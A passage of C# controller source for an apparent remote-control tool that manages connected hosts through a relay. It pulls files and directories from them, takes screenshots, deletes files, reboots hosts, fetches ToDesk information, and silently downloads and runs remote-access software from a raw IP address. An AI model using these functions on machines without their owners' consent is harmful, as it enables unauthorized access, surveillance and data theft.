                    if (File.Exists(savePath)) File.Delete(savePath);
                    File.Move(partPath, savePath);
                    AppendLog($"[文件接收完成] {savePath}  大小: {FormatSize(received)}");

                    string ext = Path.GetExtension(fnameUtf8).ToLower();
                    if (ext == ".jpg" || ext == ".bmp" || ext == ".png")
                        ShowImagePreview(savePath);
                }
                else
                {
                    AppendLog($"[文件接收未完成] {fnameUtf8}  已收 {FormatSize(received)}/{FormatSize(totalSize)}，保留 .part 待续传");
                }

                client.Close();
            }
            catch (Exception ex)
            {
                AppendLog("[文件接收] 失败: " + ex.Message);
            }
            finally
            {
                // ★ 异常路径也关连接（C12）：原先 client 只在正常路径
                // 末尾关，任何中途异常/return 都漏一个连接
                try { clientRef?.Close(); } catch { }
            }
        }

        private void WaitAndRecvFile(long resumeOffset, string uniqueId)
        {
            try
            {
                TcpClient client = new TcpClient();
                client.SendBufferSize = 1024 * 1024;
                client.ReceiveBufferSize = 1024 * 1024;
                client.Connect(RELAY_IP, FILE_PORT);
                NetworkStream stream = client.GetStream();

                // ★ 删掉原来的 string uniqueId = ... 那行，直接用参数传进来的uniqueId
                SendPacketDirect(stream, CMD_FILE_HELLO,
                    Encoding.UTF8.GetBytes("CTRL:" + uniqueId));

                

                uint cmd; byte[] data;
                if (!RecvPacket(stream, out cmd, out data)) return;
                if (cmd != CMD_FILE_BEGIN) return;

                HandleFileBegin(stream, data);

                client.Close();
            }
            catch (Exception ex)
            {
                AppendLog("[文件接收] 失败: " + ex.Message);
            }
        }

        private void WaitAndRecvDirWithTaskId(HostInfo host, string dirTaskId)
        {
            // 注册本次传输状态
            var state = new DirTransferState { DirTaskId = dirTaskId };
            _activeDirTransfers[dirTaskId] = state;

            try
            {
                // 等 HandleDirFileCount 收到文件总数（最多10秒）
                if (!state.CountReceived.Wait(10000))
                {
                    AppendLog($"[目录传输] 未收到文件数量通知，放弃 taskId={dirTaskId}");
                    return;
                }

                int totalFiles = state.TotalFiles;
                string dirName = state.DirName;

                // ★ 文件数来自被控端，先验上限再开工（C13）：异常值
                // （负数/天文数字）原先会让 CountdownEvent 抛异常或
                // 直接开爆线程；放弃时也不通知被控端开始发送
                if (totalFiles <= 0 || totalFiles > 10000)
                {
                    AppendLog($"[目录传输] 文件数异常({totalFiles})，放弃 taskId={dirTaskId}");
                    return;
                }
                AppendLog($"[{host.HostName}] [目录传输] 开始接收: {dirName}  共 {totalFiles} 个文件");

                SendCmdToHost(host, CMD_DIR_READY, Encoding.UTF8.GetBytes(dirTaskId));

                // ★ 等被控端收到CMD_DIR_READY并连上relay
                Thread.Sleep(100);

                // ★ 并发压到 4 路（C13）：原先按被控端报的文件数直接
                // 开同等数量的线程+连接，几百个文件就是几百条线程
                using (var countdown = new System.Threading.CountdownEvent(totalFiles))
                using (var gate = new System.Threading.SemaphoreSlim(4))
                {
                    for (int i = 0; i < totalFiles; i++)
                    {
                        int fileIndex = i;
                        string fileTaskId = dirTaskId + "_" + fileIndex;
                        string capturedDirName = dirName;
                        int capturedTotal = totalFiles;

                        Thread ft = new Thread(() =>
                        {
                            gate.Wait();
                            try
                            {
                                RecvOneDirFile(host.UniqueId, fileTaskId, capturedDirName,
                                    fileIndex, capturedTotal);
                            }
                            finally
                            {
                                gate.Release();
                                countdown.Signal();
                            }
                        });
                        ft.IsBackground = true;
                        ft.Start();
                    }

                    // 等所有文件接收完成，最多等 totalFiles * 60 秒
                    bool allDone = countdown.Wait(totalFiles * 60000);
                    if (allDone)
                        AppendLog($"[目录传输完成] {dirName}  共 {totalFiles} 个文件");
                    else
                        AppendLog($"[目录传输] 超时，部分文件可能未完成 taskId={dirTaskId}");
                }
            }
            finally
            {
                _activeDirTransfers.TryRemove(dirTaskId, out _);
            }
        }


        // 收到被控端发来的目录文件总数通知
        private void HandleDirFileCount(byte[] data)
        {
            string msg = Encoding.UTF8.GetString(data);
            if (msg.StartsWith("ERROR:"))
            {
                AppendLog($"[目录传输] {msg.Substring(6)}");
                return;
            }

            // ★ 新格式：目录名\n文件总数\nDirTaskID
            string[] parts = msg.Split('\n');
            if (parts.Length < 3)
            {
                AppendLog($"[目录传输] DIR_FILE_COUNT格式错误: {msg}");
                return;
            }

            string dirName = parts[0];
            int totalFiles = int.TryParse(parts[1], out int n) ? n : 0;
            string dirTaskId = parts[2].Trim();

            if (_activeDirTransfers.TryGetValue(dirTaskId, out DirTransferState state))
            {
                state.DirName = dirName;
                state.TotalFiles = totalFiles;
                state.CountReceived.Set(); // 通知等待线程
            }
            else
            {
                AppendLog($"[目录传输] 收到未知taskId的文件数通知: {dirTaskId}");
            }
        }
        // 目录传输状态（本次传输的局部状态，不再用全局字段）
        private class DirTransferState
        {
            public string DirTaskId;
            public string DirName;
            public int TotalFiles;
            // 用于等待 CMD_DIR_FILE_COUNT 包
            public System.Threading.ManualResetEventSlim CountReceived
                = new System.Threading.ManualResetEventSlim(false);
        }

        // 接收目录中单个文件的数据（从已配对的stream读取）
        // 原 HandleDirFileBegin 逻辑提取为独立方法，不再依赖外部stream参数
        private void HandleDirFileBeginFromStream(NetworkStream stream, byte[] beginData,
            int fileIndex, int totalFiles)
        {
            if (beginData.Length < 17) return;

            byte[] totalBuf = new byte[8], offsetBuf = new byte[8];
            Buffer.BlockCopy(beginData, 0, totalBuf, 0, 8);
            Buffer.BlockCopy(beginData, 8, offsetBuf, 0, 8);
            if (BitConverter.IsLittleEndian) { Array.Reverse(totalBuf); Array.Reverse(offsetBuf); }

            long totalSize = BitConverter.ToInt64(totalBuf, 0);
            // 文件名含相对路径，如 "MyDir\sub\file.txt"
            string relPath = Encoding.UTF8.GetString(beginData, 16, beginData.Length - 16);

            // ★ 相对路径来自被控端，逐段剔除 ".." 和 "." 再拼（C4）：
            // 原先直接 Path.Combine，一个 ..\..\ 就能写出程序目录；
            // 拼完再验一次必须落在程序目录内，双保险
            string[] segs = relPath.Split(new[] { '\\', '/' },
                StringSplitOptions.RemoveEmptyEntries);
            var safeSegs = new System.Collections.Generic.List<string>();
            foreach (var s in segs)
            {
                if (s != "." && s != "..") safeSegs.Add(s);
            }
            if (safeSegs.Count == 0)
            {
                AppendLog($"[目录传输] 非法相对路径已跳过: {relPath}");
                return;
            }
            string savePath = Path.Combine(
                AppDomain.CurrentDomain.BaseDirectory,
                string.Join("\\", safeSegs));
            string baseFull = Path.GetFullPath(AppDomain.CurrentDomain.BaseDirectory);
            if (!Path.GetFullPath(savePath).StartsWith(baseFull,
                    StringComparison.OrdinalIgnoreCase))
            {
                AppendLog($"[目录传输] 路径越界已跳过: {relPath}");
                return;
            }
            string saveDir = Path.GetDirectoryName(savePath);
            if (!Directory.Exists(saveDir)) Directory.CreateDirectory(saveDir);

            string partPath = savePath + ".part";

            FileStream fs = null;
            try
            {
                fs = new FileStream(partPath, FileMode.Create, FileAccess.Write);
            }
            catch (Exception ex)
            {
                AppendLog($"[目录传输] 创建文件失败: {relPath}  {ex.Message}");
                return;
            }

            long received = 0;
            var sw = System.Diagnostics.Stopwatch.StartNew();
            long lastBytes = 0, lastMs = 0;

            try
            {
                while (received < totalSize)
                {
                    uint chunkCmd; byte[] chunkData;
                    if (!RecvPacket(stream, out chunkCmd, out chunkData)) break;
                    if (chunkCmd == CMD_FILE_END) break;
                    if (chunkCmd != CMD_FILE_CHUNK) continue;

                    fs.Write(chunkData, 0, chunkData.Length);
                    received += chunkData.Length;

                    long nowMs = sw.ElapsedMilliseconds;
                    if (nowMs - lastMs >= 1000)
                    {
                        long speed = (received - lastBytes) * 1000 / Math.Max(1, nowMs - lastMs);
                        AppendLog($"[目录传输] ({fileIndex + 1}/{totalFiles}) {relPath}  " +
                                  $"{FormatSize(received)}/{FormatSize(totalSize)}  " +
                                  $"{FormatSize(speed)}/s");
                        lastMs = nowMs; lastBytes = received;
                    }
                }
            }
            finally { fs.Close(); }

            // ★ 收满才改名（C3）：未收满保留 .part 并如实报未完成
            if (received == totalSize)
            {
                if (File.Exists(savePath)) File.Delete(savePath);
                File.Move(partPath, savePath);

                AppendLog($"[目录传输] ({fileIndex + 1}/{totalFiles}) 完成: {relPath}  {FormatSize(received)}");
            }
            else
            {
                AppendLog($"[目录传输] ({fileIndex + 1}/{totalFiles}) 未完成: {relPath}  已收 {FormatSize(received)}/{FormatSize(totalSize)}，保留 .part");
            }
        }

        // 接收目录中单个文件（每个文件独立线程调用）
        private void RecvOneDirFile(string uniqueId, string fileTaskId,
    string dirName, int fileIndex, int totalFiles)
        {
            const int maxRetries = 3;
            for (int retry = 0; retry < maxRetries; retry++)
            {
                TcpClient client = null;
                NetworkStream stream = null;
                try
                {
                    client = new TcpClient();
                    client.SendBufferSize = 1024 * 1024;
                    client.ReceiveBufferSize = 1024 * 1024;

                    // ★ 第一次等久一点，重试时递增等待
                    Thread.Sleep(retry == 0 ? 800 : 500 * retry);

                    client.Connect(RELAY_IP, FILE_PORT); // 9001
                    stream = client.GetStream();

                    string hello = $"CTRL|{uniqueId}|{fileTaskId}";
                    SendPacketDirect(stream, CMD_FILE_HELLO, Encoding.UTF8.GetBytes(hello));

                    // ★ 超时改为60秒
                    client.ReceiveTimeout = 60000;
                    uint pairCmd; byte[] pairData;
                    if (!RecvPacket(stream, out pairCmd, out pairData) || pairCmd != CMD_PAIR_OK)
                    {
                        AppendLog($"[目录传输] 文件#{fileIndex} 配对失败 (重试{retry + 1}/{maxRetries}) taskId={fileTaskId}");
                        continue; // ★ 重试
                    }
                    client.ReceiveTimeout = 0;

                    uint cmd; byte[] data;
                    if (!RecvPacket(stream, out cmd, out data) || cmd != CMD_FILE_BEGIN)
                    {
                        AppendLog($"[目录传输] 文件#{fileIndex} 未收到FILE_BEGIN (重试{retry + 1}/{maxRetries})");
                        continue; // ★ 重试
                    }

                    HandleDirFileBeginFromStream(stream, data, fileIndex, totalFiles);

                    // ★ 成功，显式释放资源
                    stream.Close();
                    client.Close();
                    return; // ★ 成功退出
                }
                catch (Exception ex)
                {
                    AppendLog($"[目录传输] 文件#{fileIndex} 异常(重试{retry + 1}/{maxRetries}): {ex.Message}");
                }
                finally
                {
                    // ★ 确保异常时也释放
                    try { stream?.Close(); } catch { }
                    try { client?.Close(); } catch { }
                }
            }

            AppendLog($"[目录传输] 文件#{fileIndex} 重试{maxRetries}次均失败，放弃 taskId={fileTaskId}");
        }
        // 截图类通用封装（三种截图都用这个）
        private string SendScreenshotCmd(HostInfo host, uint screenshotCmd)
        {
            string taskId = Guid.NewGuid().ToString("N").Substring(0, 16);
            SendCmdToHost(host, screenshotCmd, Encoding.UTF8.GetBytes(taskId));
            return taskId;
        }

        private void RequestFileFromAgent(HostInfo host, string remotePath, long resumeOffset)
        {
            string taskId = Guid.NewGuid().ToString("N").Substring(0, 16);
            // 格式：文件路径|TaskID
            string payload = remotePath + "|" + taskId;
            SendCmdToHost(host, CMD_REQUEST_FILE, Encoding.UTF8.GetBytes(payload));

            string capturedTaskId = taskId;
            string capturedUniqueId = host.UniqueId;
            Thread t = new Thread(() => WaitAndRecvFileWithTaskId(capturedUniqueId, capturedTaskId));
            t.IsBackground = true;
            t.Start();
        }

        private void WaitAndRecvFileWithTaskId(string uniqueId, string taskId, string tag = "")
        {
            TcpClient client = null;
            try
            {
                client = new TcpClient();
                client.SendBufferSize = 1024 * 1024;
                client.ReceiveBufferSize = 1024 * 1024;
                client.Connect(RELAY_IP, FILE_PORT); // 9001

                NetworkStream stream = client.GetStream();

                // ★ 新握手格式：CTRL|UniqueKey|TaskID
                string hello = $"CTRL|{uniqueId}|{taskId}";
                SendPacketDirect(stream, CMD_FILE_HELLO, Encoding.UTF8.GetBytes(hello));

                // ★ 等服务端回 PAIR_OK，超时30秒
                client.ReceiveTimeout = 30000;
                uint pairCmd; byte[] pairData;
                if (!RecvPacket(stream, out pairCmd, out pairData) || pairCmd != CMD_PAIR_OK)
                {
                    AppendLog($"{tag}[文件接收] 9001配对失败或超时 taskId={taskId}");
                    return;
                }
                client.ReceiveTimeout = 0;

                // 配对成功，开始接收文件
                uint cmd; byte[] data;
                if (!RecvPacket(stream, out cmd, out data)) return;
                if (cmd != CMD_FILE_BEGIN)
                {
                    AppendLog($"{tag}[文件接收] 收到未知包: 0x{cmd:X}");
                    return;
                }
                HandleFileBegin(stream, data);
            }
            catch (Exception ex)
            {
                AppendLog($"{tag}[文件接收] 异常: {ex.Message}");
            }
            finally
            {
                client?.Close();
            }
        }
        private void WaitAndRecvFileForHost(string uniqueId)
        {
            TcpClient client = null;
            try
            {
                client = new TcpClient();
                client.SendBufferSize = 1024 * 1024;
                client.ReceiveBufferSize = 1024 * 1024;
                client.ReceiveTimeout = 30000;
                client.Connect(RELAY_IP, FILE_PORT);

                NetworkStream stream = client.GetStream();
                SendPacketDirect(stream, CMD_FILE_HELLO,
                    Encoding.UTF8.GetBytes("CTRL:" + uniqueId));
                Thread.Sleep(500);
                uint cmd; byte[] data;
                if (!RecvPacket(stream, out cmd, out data))
                {
                    AppendLog("[文件接收] 失败");
                    return;
                }
                if (cmd != CMD_FILE_BEGIN)
                {
                    AppendLog($"[文件接收] 收到未知包: 0x{cmd:X}");
                    return;
                }
                HandleFileBegin(stream, data);
            }
            catch (Exception ex)
            {
                AppendLog("[文件接收] 异常: " + ex.Message);
            }
            finally
            {
                client?.Close();
            }
        }

        // 以截图ToDesk为例，其他两个同理
        private void 获取todesk截图ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先在列表中选择被控端"); return; }
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                string taskId = Guid.NewGuid().ToString("N").Substring(0, 16);
                SendCmdToHost(host, CMD_GET_TODESK_INFO, Encoding.UTF8.GetBytes(taskId));
                AppendLog($"[{host.HostName}] 已发送获取ToDesk信息指令 taskId={taskId}");
            }
        }

        private void 结束todesk进程ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            {
                AppendLog("请先在列表中选择被控端");
                return;
            }

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送结束ToDesk进程指令");
                SendCmdToHost(host, CMD_KILL_TODESK, new byte[0]);
            }
        }

        private void contextMenuStrip_Opening(object sender, System.ComponentModel.CancelEventArgs e)
        {
            // 没有数据或没有选中行时，取消弹出右键菜单
            if (objectListView.Items.Count == 0 || objectListView.SelectedObjects.Count == 0)
            {
                e.Cancel = true;
            }
            if (_legacyModeMenuItem != null)
            {
                var selHost = objectListView.SelectedObjects.Count > 0
                    ? objectListView.SelectedObjects[0] as HostInfo : null;
                _legacyModeMenuItem.Checked = selHost != null && selHost.LegacyMode;
            }
        }

        private void 下载todeskToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            // USER_DESKTOP：被控端会自动识别PE或正常系统的当前用户桌面
            // "!" 作为 silentArgs：被控端下载完后直接运行（无参数启动），不等待退出
            string payload = "USER_DESKTOP\nhttps://newdl.todesk.com/windows/ToDesk_Lite.exe !";
            byte[] data = Encoding.UTF8.GetBytes(payload);
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 开始下载ToDesk精简版到桌面并打开...");
                SendCmdToHost(host, CMD_DOWNLOAD_TODESK, data);
            }
        }

        private void 下载文件ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            DownloadForm dlForm = new DownloadForm();
            dlForm.ShowDialog(this);
        }

        private void 下载连连控ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            // USER_DESKTOP\n完整文件保存路径（含自定义文件名）\nurl /S
            // savePath 指定完整路径（含文件名），被控端 DownloadAndRunEx 识别有扩展名则直接用
            // 注意格式：savePath 和 urlWithArgs 之间用 \n 分隔
            // savePath = USER_DESKTOP\AskLink_zyck4096.exe（控制端拼接桌面路径+自定义文件名）
            // 但被控端 ResolveSysPath 只解析标识符，不能在标识符后拼路径
            // ★ 所以 savePath 这里传完整的通配路径写法：
            //   被控端 savePathIn = "USER_DESKTOP\AskLink_zyck4096.exe"
            //   ResolveSysPath("USER_DESKTOP\AskLink_zyck4096.exe") → 不是纯标识符 → 直接返回原字符串
            //   这样会得到字面量 "USER_DESKTOP\AskLink_zyck4096.exe"，路径不对。
            //
            // ★ 正确做法：savePath 只传标识符 "USER_DESKTOP"，让被控端自动拼文件名。
            //   但文件名来自 URL 末尾 "asklink.exe"，我们需要自定义文件名。
            //   需要在被控端 savePath 支持"标识符\自定义文件名"的格式。
            //
            // ★ 最简方案（不改被控端路径解析逻辑）：
            //   直接在 savePath 里传完整的 Windows 通用路径占位，用 %PUBLIC%\Desktop 形式？不行，被控端不展开。
            //   或者：利用被控端已有逻辑——savePathIn非标识符时当普通路径直接用。
            //   控制端传 savePath = "USER_DESKTOP" + "\\" + "AskLink_zyck4096.exe"，
            //   被控端 ResolveSysPath 收到 "USER_DESKTOP\\AskLink_zyck4096.exe"，
            //   不匹配任何标识符，直接返回原字符串 "USER_DESKTOP\\AskLink_zyck4096.exe"，路径错误。
            //
            // ★ 最终正确方案：修改被控端 ResolveSysPath，支持 "USER_DESKTOP\filename.exe" 格式。
            //   见改动七。

            // savePath 末尾加 |LAUNCH，告知被控端安装完成后自动查找快捷方式启动连连控
            string payload = "USER_DESKTOP\\AskLink_zyck4096.exe|LAUNCH\nhttp://103.52.153.5:7755/download/asklink.exe /VERYSILENT";
            byte[] data = Encoding.UTF8.GetBytes(payload);
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 开始下载连连控并静默安装...");
                SendCmdToHost(host, CMD_DOWNLOAD_TODESK, data);
            }
        }

        private void 结束连连控ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送结束连连控进程指令");
                SendCmdToHost(host, CMD_KILL_ASKLINK, new byte[0]);
            }
        }

        private void 获取连连控截图ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                string taskId = SendScreenshotCmd(host, CMD_SCREENSHOT_ASKLINK);
                AppendLog($"[{host.HostName}] 已发送连连控截图指令 taskId={taskId}");
            }
        }

        private void 打开连连控ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送打开连连控指令");
                SendCmdToHost(host, CMD_OPEN_ASKLINK, new byte[0]);
            }
        }

        private void 打开todeskToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送打开ToDesk指令");
                SendCmdToHost(host, CMD_OPEN_TODESK, new byte[0]);
            }
        }

        private void 截取全屏ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                string taskId = SendScreenshotCmd(host, CMD_SCREENSHOT_FULLSCREEN);
                AppendLog($"[{host.HostName}] 已发送全屏截图指令 taskId={taskId}");
            }
        }

        private void 重启ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            string names = string.Join("、", selected.Cast<HostInfo>()
                .Where(h => h != null).Select(h => h.HostName));
            var result = MessageBox.Show(
                $"确定要重启以下被控端？\n{names}",
                "确认重启",
                MessageBoxButtons.YesNo,
                MessageBoxIcon.Warning);
            if (result != DialogResult.Yes) return;

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送重启指令");
                SendCmdToHost(host, CMD_REBOOT, new byte[0]);
            }
        }

        private void 关机ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            string names = string.Join("、", selected.Cast<HostInfo>()
                .Where(h => h != null).Select(h => h.HostName));
            var result = MessageBox.Show(
                $"确定要关闭以下被控端？\n{names}",
                "确认关机",
                MessageBoxButtons.YesNo,
                MessageBoxIcon.Warning);
            if (result != DialogResult.Yes) return;

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送关机指令");
                SendCmdToHost(host, CMD_SHUTDOWN, new byte[0]);
            }
        }

        //private void 删除文件ToolStripMenuItem_Click(object sender, EventArgs e)
        //{
        //    var selected = objectListView.SelectedObjects;
        //    if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

        //    string path = Microsoft.VisualBasic.Interaction.InputBox(
        //        "请输入要删除的文件或目录完整路径：", "删除路径", "");
        //    if (string.IsNullOrEmpty(path)) return;

        //    string names = string.Join("、", selected.Cast<HostInfo>()
        //        .Where(h => h != null).Select(h => h.HostName));
        //    var confirm = MessageBox.Show(
        //        $"确定要在以下被控端删除：\r\n{path}\r\n\r\n目标主机：{names}",
        //        "确认删除", MessageBoxButtons.YesNo, MessageBoxIcon.Warning);
        //    if (confirm != DialogResult.Yes) return;

        //    foreach (var obj in selected)
        //    {
        //        HostInfo host = obj as HostInfo;
        //        if (host == null) continue;
        //        AppendLog($"[{host.HostName}] 已发送删除指令：{path}");
        //        SendCmdToHost(host, CMD_DELETE_PATH, Encoding.UTF8.GetBytes(path));
        //    }
        //}

        private void 控制端传输文件ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            //var selected = objectListView.SelectedObjects;
            //if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            //string localPath = Microsoft.VisualBasic.Interaction.InputBox(
            //    "请输入本地文件路径：", "发送文件到被控端", "");
            //if (string.IsNullOrEmpty(localPath)) return;
            //if (!File.Exists(localPath)) { AppendLog("文件不存在: " + localPath); return; }

            //string fileName = Path.GetFileName(localPath);

            //foreach (var obj in selected)
            //{
            //    HostInfo host = obj as HostInfo;
            //    if (host == null || host.Client == null || !host.Client.Connected) continue;

            //    // 通知被控端准备接收
            //    byte[] nameBytes = Encoding.UTF8.GetBytes(fileName);
            //    SendCmdToHost(host, CMD_SEND_FILE, nameBytes);
            //    AppendLog($"[{host.HostName}] [文件发送] 通知被控端准备接收: {fileName}");
            //    // 每台被控端独立线程发送
            //    HostInfo capturedHost = host;
            //    Thread t = new Thread(() => SendFileToBgentToHost(localPath, capturedHost));
            //    t.IsBackground = true;
            //    t.Start();
            //}
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            // 检查选中的被控端是否已连接
            var connectedHosts = new System.Collections.Generic.List<HostInfo>();
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host != null && host.Client != null && host.Client.Connected)
                    connectedHosts.Add(host);
            }
            if (connectedHosts.Count == 0) { AppendLog("所选被控端均未连接"); return; }

            SendFileForm form = new SendFileForm(connectedHosts);
            form.ShowDialog(this);
        }

        private void 被控端传输文件ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            //var selected = objectListView.SelectedObjects;
            //if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            //// 被控端回传文件，只支持单选（多台机器同名文件会冲突）
            //if (selected.Count > 1)
            //{
            //    AppendLog("被控端回传文件每次只能选择一台被控端");
            //    return;
            //}

            //HostInfo host = selected[0] as HostInfo;
            //if (host == null || host.Client == null || !host.Client.Connected)
            //{
            //    AppendLog("所选被控端已断开连接");
            //    return;
            //}

            //string remotePath = Microsoft.VisualBasic.Interaction.InputBox(
            //    "请输入被控端文件路径：", "请求被控端文件", @"C:\");
            //if (string.IsNullOrEmpty(remotePath)) return;

            //string fname = Path.GetFileName(remotePath);
            //string partPath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, fname + ".part");
            //long resumeOffset = File.Exists(partPath) ? new FileInfo(partPath).Length : 0;

            //if (resumeOffset > 0)
            //    AppendLog($"[{host.HostName}] [文件请求] 续传: {fname}  已有: {resumeOffset / 1024} KB");
            //else
            //    AppendLog($"[{host.HostName}] [文件请求] 请求: {remotePath}");

            //byte[] pathBytes = Encoding.UTF8.GetBytes(remotePath);
            //SendCmdToHost(host, CMD_REQUEST_FILE, pathBytes);

            //Thread t = new Thread(() => WaitAndRecvFile(resumeOffset));
            //t.IsBackground = true;
            //t.Start();
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            if (selected.Count > 1)
            {
                AppendLog("被控端回传文件每次只能选择一台被控端");
                return;
            }

            HostInfo host = selected[0] as HostInfo;
            if (host == null || host.Client == null || !host.Client.Connected)
            {
                AppendLog("所选被控端已断开连接");
                return;
            }

            ReceiveFileForm form = new ReceiveFileForm(host);
            form.ShowDialog(this);
        }

        private void 获取目录ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            HostInfo host = selected[0] as HostInfo;
            if (host == null || host.Client == null || !host.Client.Connected)
            { AppendLog("所选被控端未连接"); return; }

            if (selected.Count > 1)
                AppendLog($"已选择多个被控端，默认获取第一个：{host.HostName}");

            // 切换主机时清空缓存和显示
            if (_browsingHost == null || _browsingHost.UniqueId != host.UniqueId)
            {
                _browsingHost = host;
                _dirCache.Clear();
                _pendingPath = null;
                treeListView1.ClearObjects();
            }

            AppendLog($"[{host.HostName}] 已发送获取磁盘列表指令");
            SendCmdToHost(host, CMD_LIST_DRIVES, new byte[0]);
        }

        private void 获取进程ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            // 多选只取第一个
            HostInfo host = selected[0] as HostInfo;
            if (host == null || host.Client == null || !host.Client.Connected)
            { AppendLog("所选被控端未连接"); return; }

            if (selected.Count > 1)
                AppendLog($"已选择多个被控端，默认获取第一个：{host.HostName}");

            AppendLog($"[{host.HostName}] 已发送获取进程列表指令");
            SendCmdToHost(host, CMD_GETPROCS, new byte[0]);
        }

        private void treeListView1_MouseDoubleClick(object sender, MouseEventArgs e)
        {
            if (treeListView1.SelectedObject is FileNode fn && fn.IsDirectory)
                treeListView1.ToggleExpansion(fn);
        }

        private void 复制路径ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            if (treeListView1.SelectedObject is FileNode fn && !string.IsNullOrEmpty(fn.FullPath))
            {
                Clipboard.SetText(fn.FullPath);
                AppendLog($"已复制路径: {fn.FullPath}");
            }
            else
            {
                AppendLog("未选中任何节点");
            }
        }

        private void 删除文件ToolStripMenuItem1_Click(object sender, EventArgs e)
        {
            var selectedFiles = _contextMenuNodes
                .Where(f => f != null && !f.IsDirectory && !string.IsNullOrEmpty(f.FullPath))
                .ToList();
            if (selectedFiles.Count == 0)
            { AppendLog("请在目录树中选择至少一个文件"); return; }
            if (_browsingHost?.Client?.Connected != true)
            { AppendLog("请先获取被控端目录"); return; }

            foreach (var fn in selectedFiles)
            {
                AppendLog($"[{_browsingHost.HostName}] 已发送删除文件指令: {fn.FullPath}");
                SendCmdToHost(_browsingHost, CMD_DELETE_PATH, Encoding.UTF8.GetBytes(fn.FullPath));
                string parentPath = Path.GetDirectoryName(fn.FullPath);
                if (parentPath != null && _dirCache.ContainsKey(parentPath))
                {
                    _dirCache[parentPath].RemoveAll(n => string.Equals(
                        n.FullPath, fn.FullPath, StringComparison.OrdinalIgnoreCase));
                    foreach (var obj in treeListView1.Objects)
                        if (RefreshNodeRecursive(obj as FileNode, parentPath)) break;
                }
            }
        }

        private void 传输目录到本地ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selectedDirs = _contextMenuNodes
        .Where(f => f != null && f.IsDirectory && !string.IsNullOrEmpty(f.FullPath))
        .ToList();

            if (selectedDirs.Count == 0)
            { AppendLog("请在目录树中选择至少一个目录"); return; }

            var selectedHosts = objectListView.SelectedObjects;
            if (selectedHosts == null || selectedHosts.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            foreach (var hostObj in selectedHosts)
            {
                HostInfo host = hostObj as HostInfo;
                if (host == null || host.Client == null || !host.Client.Connected)
                {
                    AppendLog($"[{host?.HostName ?? "未知"}] 未连接，跳过");
                    continue;
                }

                // ★ 把所有目录收集好，在单独线程里串行传输，避免并发配对冲突
                var capturedDirs = selectedDirs.ToList();
                HostInfo capturedHost = host;

                Thread t = new Thread(() =>
                {
                    foreach (var dir in capturedDirs)
                    {
                        string dirTaskId = Guid.NewGuid().ToString("N").Substring(0, 16);
                        string capturedPath = dir.FullPath;

